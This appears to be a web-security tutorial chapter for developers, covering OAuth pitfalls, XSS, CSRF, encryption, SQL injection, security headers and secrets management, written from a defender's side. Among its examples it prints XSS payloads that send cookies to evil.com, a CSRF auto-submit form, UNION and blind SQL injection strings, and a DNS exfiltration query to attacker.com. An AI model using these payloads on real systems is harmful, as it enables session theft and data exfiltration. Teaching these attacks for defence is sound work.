# Security Deep Dive

## The Problem This Solves

Level 1 covered security basics. This level explores how attacks actually work, why common defenses fail, and how to design systems that are secure by default.

## Why Beginners Misunderstand This

Security is often treated as a checklist: "Use HTTPS, hash passwords, sanitize inputs." But attackers don't follow checklists. Understanding attack mechanics—how XSS payloads execute, how OAuth flows can be hijacked, how encryption can be misused—is essential for building truly secure systems.

---

## OAuth 2.0 Deep Dive

### Why OAuth Exists

**Problem:** You want users to grant limited access to their data on Service A to Service B, without sharing their password.

**Example:** A printing app needs to access your Google Photos, but you don't want to give it your Google password.

### OAuth Flows

```
┌─────────────────────────────────────────────────────────────────┐
│                    AUTHORIZATION CODE FLOW                       │
│              (Most secure, for server-side apps)                 │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ┌──────┐      1. Redirect to auth server     ┌──────────────┐  │
│  │ User │ ────────────────────────────────▶  │ Auth Server  │  │
│  └──────┘                                     │ (Google)     │  │
│     │                                         └──────────────┘  │
│     │  2. User logs in, grants permission           │           │
│     │                                               │           │
│     │       3. Redirect with auth code              │           │
│     │  ◀────────────────────────────────────────────┘           │
│     │                                                           │
│     ▼                                                           │
│  ┌──────────┐   4. Exchange code for token   ┌──────────────┐  │
│  │  Your    │ ──────────────────────────────▶│ Auth Server  │  │
│  │  Server  │ ◀─────────────────────────────│              │  │
│  └──────────┘   5. Return access_token       └──────────────┘  │
│                                                                  │
│  Code is short-lived, single-use, and requires client_secret    │
│  to exchange. Attacker intercepting code can't use it.          │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

```
┌─────────────────────────────────────────────────────────────────┐
│                    PKCE FLOW                                     │
│     (For mobile/SPA apps that can't keep secrets)                │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  Before redirect:                                                │
│  1. Generate code_verifier (random string)                       │
│  2. Create code_challenge = SHA256(code_verifier)                │
│                                                                  │
│  ┌──────┐    Redirect with code_challenge    ┌──────────────┐   │
│  │ App  │ ──────────────────────────────────▶│ Auth Server  │   │
│  └──────┘                                    └──────────────┘   │
│     │                                               │            │
│     │     Redirect with auth code                   │            │
│     │ ◀─────────────────────────────────────────────┘            │
│     │                                                            │
│     │    Exchange code + code_verifier                           │
│     │ ──────────────────────────────────────▶                    │
│     │                                                            │
│  Auth server verifies: SHA256(code_verifier) == code_challenge   │
│  Attacker intercepting code can't use it without verifier        │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

### OAuth Security Pitfalls

**1. State Parameter Missing**
```
Attack: CSRF on OAuth callback
1. Attacker starts OAuth flow, gets authorization URL
2. Attacker sends URL to victim
3. Victim clicks, completes OAuth
4. Victim's account linked to attacker's external account

Prevention:
1. Generate random state parameter
2. Store in session before redirect
3. Verify state matches on callback
```

```python
# Good implementation
@app.route('/login/google')
def google_login():
    state = secrets.token_urlsafe(32)
    session['oauth_state'] = state
    return redirect(f"https://accounts.google.com/o/oauth2/auth?state={state}&...")

@app.route('/callback')
def oauth_callback():
    if request.args.get('state') != session.get('oauth_state'):
        abort(400, "Invalid state parameter")
    # Continue with token exchange
```

**2. Open Redirect in callback**
```
Vulnerable: /callback?redirect_uri=https://evil.com
Attacker can steal authorization codes

Prevention:
- Whitelist allowed redirect URIs
- Validate redirect URI matches registered app
```

**3. Token Leakage**
```
Access tokens in:
- URL query parameters (logged in server logs, browser history)
- Referer headers (leaked to external resources)
- LocalStorage with XSS vulnerability

Prevention:
- Use authorization code flow, not implicit
- Tokens in Authorization header, not URL
- Short token lifetimes with refresh tokens
```

---

## XSS Attack Mechanics

### How XSS Actually Works

**Stored XSS (Most dangerous):**
```
1. Attacker posts comment with script:
   <script>fetch('https://evil.com/steal?c='+document.cookie)</script>

2. Server stores in database without sanitization

3. When other users view the page:
   - Browser receives the script in HTML
   - Browser executes script (same origin, fully trusted)
   - User's cookies sent to attacker

4. Attacker uses stolen session cookie to impersonate user
```

**Reflected XSS:**
```
1. Vulnerable search page:
   /search?q=<user input>
   Response: "Results for: <user input>"

2. Attacker crafts URL:
   /search?q=<script>document.location='https://evil.com/steal?c='+document.cookie</script>

3. Attacker sends link to victim
4. Victim clicks, script executes, cookies stolen
```

**DOM-based XSS:**
```javascript
// Vulnerable code
document.getElementById('output').innerHTML = location.hash.substr(1);

// Attack URL
https://example.com/page#<img src=x onerror=alert(1)>

// Script never goes to server, pure client-side execution
```

### XSS Prevention Layers

**Layer 1: Output Encoding**
```python
# Bad
f"<div>Welcome, {user.name}</div>"

# Good - context-aware encoding
from markupsafe import escape
f"<div>Welcome, {escape(user.name)}</div>"

# Outputs: <div>Welcome, &lt;script&gt;alert(1)&lt;/script&gt;</div>
```

**Context-specific encoding:**
```html
<!-- HTML context -->
<div>{{ html_escape(user_input) }}</div>

<!-- JavaScript context -->
<script>var name = "{{ js_escape(user_input) }}";</script>

<!-- URL context -->
<a href="/search?q={{ url_escape(user_input) }}">Search</a>

<!-- CSS context -->
<div style="color: {{ css_escape(user_input) }}"></div>
```

**Layer 2: Content Security Policy**
```http
Content-Security-Policy: 
  default-src 'self';
  script-src 'self' https://trusted-cdn.com;
  style-src 'self' 'unsafe-inline';
  img-src *;
  connect-src 'self' https://api.example.com;
  frame-ancestors 'none';
```

**What CSP blocks:**
```html
<!-- Blocked: inline script -->
<script>alert(1)</script>

<!-- Blocked: inline event handler -->
<img src=x onerror=alert(1)>

<!-- Blocked: script from untrusted source -->
<script src="https://evil.com/bad.js"></script>

<!-- Allowed: script from trusted CDN -->
<script src="https://trusted-cdn.com/app.js"></script>
```

**Layer 3: HttpOnly Cookies**
```http
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
```

Even if XSS executes, `document.cookie` can't read the session cookie.

**Layer 4: Sanitization for Rich Content**
```python
import bleach

# Allow limited HTML tags
clean_html = bleach.clean(
    user_html,
    tags=['p', 'br', 'b', 'i', 'u', 'a'],
    attributes={'a': ['href']},
    protocols=['http', 'https']
)
```

---

## CSRF Deep Dive

### Attack Mechanics

```
┌─────────────────────────────────────────────────────────────────┐
│                    CSRF ATTACK FLOW                              │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  1. User logs into bank.com, session cookie set                 │
│     Set-Cookie: session=abc123                                   │
│                                                                  │
│  2. User visits evil.com (different tab, email link, etc.)      │
│                                                                  │
│  3. evil.com contains:                                           │
│     <form action="https://bank.com/transfer" method="POST">     │
│       <input name="to" value="attacker">                        │
│       <input name="amount" value="10000">                       │
│     </form>                                                      │
│     <script>document.forms[0].submit();</script>                │
│                                                                  │
│  4. Browser sends POST to bank.com                               │
│     - Includes bank.com cookies automatically                   │
│     - Bank sees valid session, processes transfer               │
│                                                                  │
│  5. Attacker receives $10,000                                   │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

### Why Cookies Are Vulnerable

```
Cookie same-site policy (before SameSite attribute):
- Cookies sent to domain regardless of originating site
- bank.com cookie sent whether request comes from:
  - bank.com (legitimate)
  - evil.com (attack)
  - email link
  - embedded iframe

Browser doesn't distinguish between:
- User intentionally clicking on bank.com
- Malicious site triggering request to bank.com
```

### Modern CSRF Defenses

**Defense 1: SameSite Cookies**
```http
Set-Cookie: session=abc123; SameSite=Strict

SameSite=Strict: Cookie only sent for same-site requests
SameSite=Lax: Sent for same-site + top-level navigation (links)
SameSite=None: Always sent (requires Secure flag)
```

**Defense 2: CSRF Tokens**
```html
<!-- Token embedded in form -->
<form method="POST" action="/transfer">
  <input type="hidden" name="csrf_token" value="random_token_xyz">
  <input name="to" value="">
  <input name="amount" value="">
  <button>Transfer</button>
</form>
```

```python
# Server generates and validates
@app.before_request
def csrf_protect():
    if request.method in ['POST', 'PUT', 'DELETE']:
        token = session.get('csrf_token')
        if not token or token != request.form.get('csrf_token'):
            abort(403)

@app.route('/form')
def show_form():
    if 'csrf_token' not in session:
        session['csrf_token'] = secrets.token_urlsafe(32)
    return render_template('form.html', csrf_token=session['csrf_token'])
```

**Defense 3: Double-Submit Cookie**
```javascript
// Set CSRF token in cookie AND header
document.cookie = "csrf=random_value; SameSite=Strict";

fetch('/api/transfer', {
  method: 'POST',
  headers: {
    'X-CSRF-Token': getCookie('csrf')  // Must read and send manually
  }
});
```

Server verifies cookie value matches header value. Attacker can't read the cookie from another origin.

**Defense 4: Custom Headers**
```javascript
fetch('/api/transfer', {
  method: 'POST',
  headers: {
    'X-Requested-With': 'XMLHttpRequest'  // Custom header
  }
});
```

Simple cross-origin requests (form submissions) cannot include custom headers. Server rejects requests without the header.

---

## Encryption vs Hashing

### When to Use What

```
┌─────────────────────────────────────────────────────────────────┐
│                    ENCRYPTION vs HASHING                         │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ENCRYPTION (Reversible)                                        │
│  ───────────────────────                                        │
│  Input: "secret message"                                        │
│  Key:   "my_secret_key"                                         │
│  Output: "3d4f8a9b2c1e..."  (encrypted)                        │
│                                                                  │
│  Can be decrypted back to original with key                     │
│                                                                  │
│  Use for:                                                        │
│  - Data that needs to be read later (stored passwords: NO!)     │
│  - API keys stored in database                                   │
│  - Sensitive user data (SSN, credit cards)                      │
│  - Messages in transit                                           │
│                                                                  │
│  HASHING (Irreversible)                                         │
│  ────────────────────────                                       │
│  Input: "user_password"                                          │
│  Output: "5f4dcc3b5aa765d61d8327deb882cf99" (hash)             │
│                                                                  │
│  Cannot be reversed to get original                              │
│                                                                  │
│  Use for:                                                        │
│  - Passwords (verify without storing)                            │
│  - File integrity checking                                       │
│  - Data deduplication                                            │
│  - Bloom filters                                                 │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

### Password Hashing Done Right

```python
# BAD: Fast hash
import hashlib
hashed = hashlib.sha256(password.encode()).hexdigest()
# Problem: Attacker can try billions of passwords per second

# BAD: Even with salt
salt = os.urandom(16)
hashed = hashlib.sha256(salt + password.encode()).hexdigest()
# Problem: Still too fast

# GOOD: Slow hash with bcrypt
import bcrypt
hashed = bcrypt.hashpw(password.encode(), bcrypt.gensalt(rounds=12))
# 12 rounds ≈ 200ms per hash
# Attacker limited to ~5 attempts per second per CPU

# BETTER: Argon2 (memory-hard)
from argon2 import PasswordHasher
ph = PasswordHasher(
    time_cost=3,      # iterations
    memory_cost=65536, # KB of memory
    parallelism=4      # threads
)
hashed = ph.hash(password)
# Requires significant memory, making GPU attacks expensive
```

### Encryption in Practice

**Symmetric Encryption (Same key for encrypt/decrypt):**
```python
from cryptography.fernet import Fernet

# Generate key (store securely!)
key = Fernet.generate_key()

# Encrypt
cipher = Fernet(key)
encrypted = cipher.encrypt(b"sensitive data")

# Decrypt
decrypted = cipher.decrypt(encrypted)
```

**Asymmetric Encryption (Public/private key pair):**
```python
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes

# Generate key pair
private_key = rsa.generate_private_key(
    public_exponent=65537,
    key_size=2048
)
public_key = private_key.public_key()

# Encrypt with public key (anyone can encrypt)
ciphertext = public_key.encrypt(
    b"secret message",
    padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA256()),
        algorithm=hashes.SHA256(),
        label=None
    )
)

# Decrypt with private key (only holder can decrypt)
plaintext = private_key.decrypt(
    ciphertext,
    padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA256()),
        algorithm=hashes.SHA256(),
        label=None
    )
)
```

**Common Mistakes:**
```python
# Using ECB mode (patterns visible)
# DON'T
cipher = AES.new(key, AES.MODE_ECB)

# Use GCM mode (authenticated encryption)
# DO
cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)

# Hardcoded keys
# DON'T
key = b"hardcoded_secret_key_12345"

# Load from secure storage
# DO
key = os.environ.get('ENCRYPTION_KEY')
key = secrets_manager.get_secret('encryption-key')

# Reusing nonces/IVs
# DON'T use same nonce twice with same key
# DO generate unique nonce for each encryption
```

---

## SQL Injection Deep Dive

### Attack Mechanics

```sql
-- Vulnerable query building
query = f"SELECT * FROM users WHERE email = '{email}' AND password = '{password}'"

-- Normal input:
-- email = "john@example.com"
-- password = "secret123"
-- Query: SELECT * FROM users WHERE email = 'john@example.com' AND password = 'secret123'

-- Attack input:
-- email = "admin@example.com' OR '1'='1' --"
-- password = "anything"
-- Query: SELECT * FROM users WHERE email = 'admin@example.com' OR '1'='1' --' AND password = 'anything'
-- The -- comments out the rest, OR '1'='1' always true
-- Returns all users, including admin
```

### Types of SQL Injection

**In-band (Classic):**
```sql
-- Error-based: Extract data through error messages
' UNION SELECT username, password FROM users--

-- Union-based: Append results to legitimate query
' UNION SELECT credit_card, cvv FROM payments--
```

**Blind:**
```sql
-- Boolean-based: Infer data from true/false responses
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--
-- If page loads normally, first char is 'a'

-- Time-based: Infer data from response delays
' AND IF((SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a', SLEEP(5), 0)--
-- If response takes 5 seconds, first char is 'a'
```

**Out-of-band:**
```sql
-- DNS exfiltration
' UNION SELECT LOAD_FILE(CONCAT('\\\\',password,'.attacker.com\\a'))--
-- Database makes DNS request to password.attacker.com
```

### Prevention

**Parameterized Queries (Always use):**
```python
# Good - parameters are escaped automatically
cursor.execute(
    "SELECT * FROM users WHERE email = %s AND password = %s",
    (email, password_hash)
)

# SQLAlchemy ORM
user = session.query(User).filter(User.email == email).first()

# SQLAlchemy Core
stmt = select(users).where(users.c.email == email)
```

**Stored Procedures (Partial protection):**
```sql
CREATE PROCEDURE GetUser(IN user_email VARCHAR(255))
BEGIN
    SELECT * FROM users WHERE email = user_email;
END;
```
Still vulnerable if procedure builds dynamic SQL.

**Whitelist Validation (For dynamic queries):**
```python
# When you MUST build dynamic queries
ALLOWED_COLUMNS = {'name', 'email', 'created_at'}
ALLOWED_DIRECTIONS = {'ASC', 'DESC'}

def get_sorted_users(column, direction):
    if column not in ALLOWED_COLUMNS:
        raise ValueError(f"Invalid column: {column}")
    if direction not in ALLOWED_DIRECTIONS:
        raise ValueError(f"Invalid direction: {direction}")
    
    # Now safe to interpolate (but still use params for values)
    query = f"SELECT * FROM users ORDER BY {column} {direction}"
    return cursor.execute(query)
```

---

## Security Headers Comprehensive

```nginx
# Prevent clickjacking
add_header X-Frame-Options "DENY";
# Or allow same origin: "SAMEORIGIN"

# Prevent MIME-sniffing
add_header X-Content-Type-Options "nosniff";

# Enable browser XSS filter (legacy)
add_header X-XSS-Protection "1; mode=block";

# Enforce HTTPS
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload";

# Control referrer information
add_header Referrer-Policy "strict-origin-when-cross-origin";

# Feature policy / Permissions policy
add_header Permissions-Policy "geolocation=(), microphone=(), camera=()";

# Content Security Policy
add_header Content-Security-Policy "
    default-src 'self';
    script-src 'self' https://cdn.example.com;
    style-src 'self' 'unsafe-inline';
    img-src 'self' data: https:;
    font-src 'self' https://fonts.gstatic.com;
    connect-src 'self' https://api.example.com;
    frame-ancestors 'none';
    base-uri 'self';
    form-action 'self';
";
```

---

## Secrets Management

### Problems with Environment Variables

```bash
# Environment variables are visible to:
# - Process listing (ps auxe)
# - Container inspection (docker inspect)
# - Log aggregation if logged
# - Child processes

# Better than hardcoding, but not ideal for sensitive secrets
DATABASE_URL="postgresql://user:password@host/db"
```

### Secrets Management Solutions

**HashiCorp Vault:**
```python
import hvac

client = hvac.Client(url='https://vault.example.com:8200')
client.token = os.environ['VAULT_TOKEN']

# Read secret
secret = client.secrets.kv.v2.read_secret_version(path='myapp/database')
db_password = secret['data']['data']['password']

# Secrets are:
# - Centrally managed
# - Access controlled by policy
# - Audit logged
# - Can be rotated
```

**AWS Secrets Manager:**
```python
import boto3
import json

client = boto3.client('secretsmanager')
response = client.get_secret_value(SecretId='myapp/database')
secret = json.loads(response['SecretString'])
db_password = secret['password']
```

### Secret Rotation

```python
# Bad: Static secret, never rotated
DB_PASSWORD = "static_password_forever"

# Good: Secrets that can be rotated
class DatabaseConnection:
    def __init__(self, secrets_client, secret_name):
        self.secrets_client = secrets_client
        self.secret_name = secret_name
        self._connection = None
        self._secret_version = None
    
    def get_connection(self):
        current_version = self._get_secret_version()
        
        if self._connection is None or self._secret_version != current_version:
            credentials = self._fetch_credentials()
            self._connection = create_connection(credentials)
            self._secret_version = current_version
        
        return self._connection
```

---

## Production Notes

### Security Logging

```python
# Log security events
logger.info("User login", extra={
    "event_type": "authentication",
    "action": "login",
    "user_id": user.id,
    "ip_address": request.remote_addr,
    "user_agent": request.user_agent.string,
    "success": True
})

logger.warning("Failed login attempt", extra={
    "event_type": "authentication",
    "action": "login",
    "email": email,  # Don't log password!
    "ip_address": request.remote_addr,
    "failure_reason": "invalid_password"
})

logger.error("Privilege escalation attempt", extra={
    "event_type": "authorization",
    "action": "access_denied",
    "user_id": user.id,
    "resource": f"/admin/users/{target_user_id}",
    "required_role": "admin",
    "user_role": user.role
})
```

### Rate Limiting Authentication

```python
from redis import Redis
from datetime import datetime, timedelta

redis = Redis()

def check_rate_limit(identifier, max_attempts=5, window_seconds=300):
    key = f"login_attempts:{identifier}"
    current = redis.get(key)
    
    if current and int(current) >= max_attempts:
        ttl = redis.ttl(key)
        raise RateLimitError(f"Too many attempts. Try again in {ttl} seconds.")
    
    pipe = redis.pipeline()
    pipe.incr(key)
    pipe.expire(key, window_seconds)
    pipe.execute()

@app.route('/login', methods=['POST'])
def login():
    email = request.json['email']
    
    # Rate limit by email and IP
    try:
        check_rate_limit(f"email:{email}")
        check_rate_limit(f"ip:{request.remote_addr}")
    except RateLimitError as e:
        return jsonify({"error": str(e)}), 429
    
    # Process login...
```

---

## Interview Signals

**Strong answer to "Walk through how an XSS attack works and how to prevent it":**

"XSS exploits the browser's trust in content from a website. In stored XSS, an attacker submits malicious JavaScript that gets saved to the database—like a forum comment containing a script tag. When other users view that content, their browsers execute the script because it came from the trusted domain. The script can steal cookies, make requests as the user, or modify the page.

Prevention requires multiple layers. First, output encoding—when rendering user content, escape it for the context. HTML escaping for body content, JavaScript escaping inside script tags, URL encoding for attributes. Frameworks usually do this by default, but you can bypass it accidentally with things like React's dangerouslySetInnerHTML.

Second, Content Security Policy headers tell browsers which scripts are allowed to execute. A strict CSP that disallows inline scripts blocks most XSS even if encoding is missed.

Third, HttpOnly cookies prevent JavaScript from reading session cookies, limiting the damage even if XSS executes.

In a recent project, we implemented CSP in report-only mode first, found several violations from legacy inline scripts, refactored those to external files, then enforced the policy. We also added automated tests that try common XSS payloads against our endpoints."

**Weak answer:**
"You should sanitize user input" without explaining how attacks work or defense in depth.

**Follow-up to expect:** "How would you handle a case where you need to allow some HTML from users?"
